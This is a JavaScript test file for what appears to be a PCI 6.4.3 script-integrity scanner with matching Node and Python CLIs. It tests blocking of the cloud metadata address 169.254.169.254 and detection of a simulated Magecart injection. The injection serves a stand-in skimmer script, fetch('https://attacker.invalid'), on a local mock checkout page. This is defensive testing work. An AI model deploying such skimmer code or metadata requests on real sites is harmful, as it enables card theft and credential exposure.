import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const CLI_BIN = path.resolve(__dirname, "../bin/pci643.mjs");
const PY_ROOT = path.resolve(__dirname, "../python");

function execAsync(cmd, args, env = process.env) {
  return new Promise((resolve) => {
    execFile(cmd, args, { encoding: "utf8", env }, (err, stdout, stderr) => {
      resolve({
        status: err ? (typeof err.code === "number" ? err.code : 1) : 0,
        stdout: stdout ?? "",
        stderr: stderr ?? "",
      });
    });
  });
}

function runNodeCli(args) {
  return execAsync(process.execPath, [CLI_BIN, ...args]);
}

function runPyCli(args) {
  return execAsync("python3", ["-B", "-m", "pci643", ...args], {
    ...process.env,
    PYTHONPATH: PY_ROOT,
    PYTHONDONTWRITEBYTECODE: "1",
  });
}

test("CLI SSRF guard blocks 169.254.169.254 by default (exit 2)", async () => {
  const res = await runNodeCli(["scan", "--url", "http://169.254.169.254/latest/meta-data/"]);
  assert.equal(res.status, 2);
  assert.match(res.stderr, /Blocked private IP/i);

  const pyRes = await runPyCli(["scan", "--url", "http://169.254.169.254/latest/meta-data/"]);
  assert.equal(pyRes.status, 2);
  assert.match(pyRes.stderr, /Blocked private/i);
});

test("Node & Python CLIs produce identical SHA-256 baseline fingerprints and detect tampering with exit 1", async () => {
  let tampered = false;
  const server = http.createServer((req, res) => {
    if (req.url === "/app.js") {
      res.writeHead(200, { "Content-Type": "application/javascript" });
      res.end(tampered ? "console.log('MUTATED-PAY');" : "console.log('CLEAN-PAY');");
      return;
    }
    if (req.url === "/skimmer.js") {
      res.writeHead(200, { "Content-Type": "application/javascript" });
      res.end("fetch('https://attacker.invalid');");
      return;
    }
    const headers = {
      "Content-Type": "text/html; charset=utf-8",
      "Strict-Transport-Security": "max-age=31536000",
      "X-Frame-Options": "DENY",
      "X-Content-Type-Options": "nosniff",
    };
    if (!tampered) {
      headers["Content-Security-Policy"] = "default-src 'self'; script-src 'self'";
    }
    res.writeHead(200, headers);
    res.end(`<!doctype html><html><head>
      <script src="/app.js"></script>
      ${tampered ? '<script src="/skimmer.js"></script>' : ""}
      <script>window.__BOOT__ = { ok: true };</script>
    </head><body>Checkout</body></html>`);
  });

  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  const { port } = server.address();
  const baseUrl = `http://127.0.0.1:${port}/checkout`;
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "pci643-test-"));
  const nodeBaseFile = path.join(tmpDir, "node-baseline.json");
  const nodeCsvFile = path.join(tmpDir, "inventory.csv");
  const pyBaseFile = path.join(tmpDir, "py-baseline.json");

  try {
    // 1. Init baseline with Node CLI + CSV export
    const initNode = await runNodeCli(["init", "--url", baseUrl, "--out", nodeBaseFile, "--csv", nodeCsvFile, "--allow-localhost"]);
    assert.equal(initNode.status, 0, initNode.stderr);
    const nodeSnap = JSON.parse(fs.readFileSync(nodeBaseFile, "utf8"));
    assert.equal(nodeSnap.schemaVersion, "pci643-baseline/v1");
    assert.match(nodeSnap.baselineFingerprint, /^sha256:[0-9a-f]{64}$/);
    assert.ok(fs.readFileSync(nodeCsvFile, "utf8").includes("Business Justification (Req 6.4.3)"));

    // 2. Init baseline with Python CLI — MUST match Node.js SHA-256 baselineFingerprint byte-for-byte!
    const initPy = await runPyCli(["init", "--url", baseUrl, "--out", pyBaseFile, "--allow-localhost"]);
    assert.equal(initPy.status, 0, initPy.stderr);
    const pySnap = JSON.parse(fs.readFileSync(pyBaseFile, "utf8"));
    assert.equal(pySnap.scriptsFingerprint, nodeSnap.scriptsFingerprint);
    assert.equal(pySnap.headersFingerprint, nodeSnap.headersFingerprint);
    assert.equal(pySnap.baselineFingerprint, nodeSnap.baselineFingerprint);

    // 3. Clean check -> PASS (exit 0) for both CLIs
    const cleanNode = await runNodeCli(["check", "--url", baseUrl, "--baseline", nodeBaseFile, "--allow-localhost", "--json"]);
    assert.equal(cleanNode.status, 0);
    assert.equal(JSON.parse(cleanNode.stdout).verdict, "PASS");

    const cleanPy = await runPyCli(["check", "--url", baseUrl, "--baseline", nodeBaseFile, "--allow-localhost", "--json"]);
    assert.equal(cleanPy.status, 0);
    assert.equal(JSON.parse(cleanPy.stdout).verdict, "PASS");

    // 4. Simulate live Magecart attack (mutate script + inject rogue script + strip CSP) -> exit 1!
    tampered = true;
    const failNode = await runNodeCli(["check", "--url", baseUrl, "--baseline", nodeBaseFile, "--allow-localhost", "--json"]);
    assert.equal(failNode.status, 1);
    const nodeDiff = JSON.parse(failNode.stdout);
    assert.equal(nodeDiff.verdict, "TAMPER_DETECTED");
    assert.ok(nodeDiff.changes.some((c) => c.code === "UNAUTHORIZED_SCRIPT_ADDED"));
    assert.ok(nodeDiff.changes.some((c) => c.code === "SCRIPT_HASH_MODIFIED"));
    assert.ok(nodeDiff.changes.some((c) => c.code === "SECURITY_HEADER_REMOVED"));

    const failPy = await runPyCli(["check", "--url", baseUrl, "--baseline", nodeBaseFile, "--allow-localhost", "--json"]);
    assert.equal(failPy.status, 1);
    const pyDiff = JSON.parse(failPy.stdout);
    assert.equal(pyDiff.verdict, "TAMPER_DETECTED");
    assert.ok(pyDiff.changes.some((c) => c.code === "UNAUTHORIZED_SCRIPT_ADDED"));
  } finally {
    server.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
